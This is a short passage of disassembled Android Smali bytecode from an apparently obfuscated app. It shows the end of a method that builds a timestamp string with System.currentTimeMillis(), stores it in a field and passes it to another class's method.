    invoke-direct {p2}, Ljava/lang/StringBuilder;-><init>()V

    .line 40
    .line 41
    .line 42
    const-string v1, ""

    .line 43
    .line 44
    invoke-virtual {p2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 45
    .line 46
    .line 47
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    .line 48
    .line 49
    .line 50
    move-result-wide v1

    .line 51
    invoke-virtual {p2, v1, v2}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 52
    .line 53
    .line 54
    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 55
    .line 56
    .line 57
    move-result-object p2

    .line 58
    iput-object p2, p0, Lj1/u;->d:Ljava/lang/String;

    .line 59
    .line 60
    invoke-virtual {p1, v0, p0}, Ln1/c;->L(Ljava/lang/String;Lj1/u;)J

    .line 61
    .line 62
    .line 63
    return-void
.end method
